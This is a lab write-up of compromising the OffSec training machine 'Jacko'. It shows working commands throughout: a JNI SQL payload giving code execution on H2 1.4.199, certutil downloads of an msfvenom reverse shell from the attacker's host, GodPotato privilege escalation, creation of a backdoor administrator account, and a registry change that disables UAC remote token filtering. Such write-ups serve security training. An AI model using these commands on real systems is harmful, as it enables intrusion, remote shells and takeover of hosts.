# Lab Report - Jacko


# Overview 
- **Difficulty**: Medium
- **Community Rating**: Hard
- **Platform**: Windows
- **Link**: https://portal.offsec.com/machine/jacko-264/overview/details

## Resolution Summary 
A vulnerable version of H2 Database HTTP console (`1.4.199`) allows for JNI code execution, leading to a foothold on the target. Afterwards, `SeImpersonatePrivilge` being enabled, it was abused to gain SYSTEM-level command execution, add a new local administrator, disable (UAC) `LocalAccountTokenFilterPolicy` and gain a SYSTEM shell via psexec.

# Information Gathering 
- First of all, we performed an Nmap scan with the aim of discovering online services. We noticed an H2 console running on HTTP port 8082: 
```bash
sudo nmap 192.168.157.66 -p- -sCV
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- After accessing the web application on port 8082, we were greeted with a login portal. A quick internet research allows us to find H2 default credentials, which we used to gain a credentialed access to the H2 console 
	- **`sa:`**
```bash
http://192.168.157.66:8082/login.jsp?jsessionid=f613fbb81d17c292f793c6e5c110fb92
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>

# Exploitation
- We noticed that `H2 Database 1.4.199` was running, which is vulnerable to [JNI RCE](https://www.exploit-db.com/exploits/49384).
```bash
http://192.168.157.66:8082/login.do?jsessionid=e04a673fe275dbefc80bdf1276400018
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- Using this PoC, we could execute OS commands (`whoami` here), confirmed RCE vulnerability: 
	- Simply copy and paste each of the three block, then execute them all in one go
	- After the initial run, we can execute OS commands by only using: 
```sql
CALL JNIScriptEngine_eval('new java.util.Scanner(java.lang.Runtime.getRuntime().exec("whoami").getInputStream()).useDelimiter("\\Z").next()');
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- Next, we aimed at getting a reverse shell on the target.

- First, we tested for outbound connectivity to see if the target can fetch files from our machine.
- We created a dummy file `test.txt` and hosted it with a python HTTP server: 
```bash
echo "test" > test.txt
python3 -m http.server 80
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- On the H2 console, we could successfully download the file: 
```sql
CALL JNIScriptEngine_eval('new java.util.Scanner(java.lang.Runtime.getRuntime().exec("certutil.exe -urlcache -split -f http://192.168.45.173/test.txt C:/Users/Public/test.txt").getInputStream()).useDelimiter("\\Z").next()');
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Therefore, we generated a reverse shell: 
```bash
msfvenom msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.173 LPORT=445 -f exe -o reverse.exe
```

- Then we downloaded it the target: 
```sql
CALL JNIScriptEngine_eval('new java.util.Scanner(java.lang.Runtime.getRuntime().exec("certutil.exe -urlcache -split -f http://192.168.45.173/reverse.exe C:/Users/Public/reverse.exe").getInputStream()).useDelimiter("\\Z").next()');
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


- We started a listener: 
```bash
penelope -p 445
```

- Then we executed the reverse shell, allowing us to gain a shell session on the target: 
```sql
CALL JNIScriptEngine_eval('new java.util.Scanner(java.lang.Runtime.getRuntime().exec("C:/Users/Public/reverse.exe").getInputStream()).useDelimiter("\\Z").next()');
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>

# Privilege Escalation
- We noticed that our current shell was partially "broken", as we couldn't run commands such as `whoami`. It stemmed from the `PATH` variable not being properly configured: 
```cmd
echo %PATH%
```
<p align="center">
  <img src="./assets/Screenshots/side1.png" />
</p>


- To fix it, we added default binaries location in the PATH variable:
```cmd
set PATH=C:\Windows\System32;C:\Windows;C:\Windows\System32\Wbem
```

- Afterwards, we could run commands normally, and we discovered that we had `SeImpersonatePrivilege` enabled:
```cmd
whoami /priv
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- Knowing that, we uploaded the `GodPotato` exploit on the target: 
```cmd
certutil.exe -urlcache -split -f http://192.168.45.173/GodPotato-NET4.exe C:/Users/Public/GodPotato.exe
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- Then we created and added a new user to the administrators' group: 
```cmd
C:/Users/Public/GodPotato.exe -cmd "net user hacker Password123! /add"
C:/Users/Public/GodPotato.exe -cmd "net localgroup administrators hacker /add"
net localgroup administrators
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- We attempted to gain a shell via `psexec` but we couldn't at first: 
```bash
psexec.py jacko/hacker:'Password123!'@192.168.157.66
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- Not knowing the exact source of the issue, we first validated our new account's access: 
```bash
nxc smb 192.168.157.66 -u hacker -p 'Password123!'
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


- Following that, we assumed that elevated privileges where dropped at some point, the culprit likely being UAC (token filtering).
- We edited `LocalAccountTokenFilterPolicy` to remove restrictions on token for local accounts connecting remotely: 
```cmd
C:/Users/Public/GodPotato.exe -cmd "reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f"
```
<p align="center">
  <img src="./assets/Screenshots/14.png" />
</p>


- Afterwards, we could gain a SYSTEM shell using `psexec` and retrieve the flags:
```cmd
psexec.py jacko/hacker:'Password123!'@192.168.157.66
whoami
type C:\Users\tony\Desktop\local.txt && type C:\Users\Administrator\Desktop\proof.txt & whoami && ipconfig
```
<p align="center">
  <img src="./assets/Screenshots/15.png" />
</p>


# Trophy 
**local.txt → `eb6f92c04203e9c759e2569ddbd08895`**  

**proof.txt → `f25e277e663a30038b8790818caa5c71`**

# Lessons Learned
- If usual commands fail, instead of jumping to Restricted Shell Escape, verify that the PATH variable is correctly set up.
	- You can verify PATH then  add the common binaries' directories with: 
```cmd
echo %PATH%
set PATH=C:\Windows\System32;C:\Windows;C:\Windows\System32\Wbem
```

- If you can remotely log in as a local administrator (`nxc smb`) but you cannot get an elevated shell, it may stem from UAC restrictions on local account connecting remotely. It can be disabled with (requires elevated privileges):
```cmd
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```
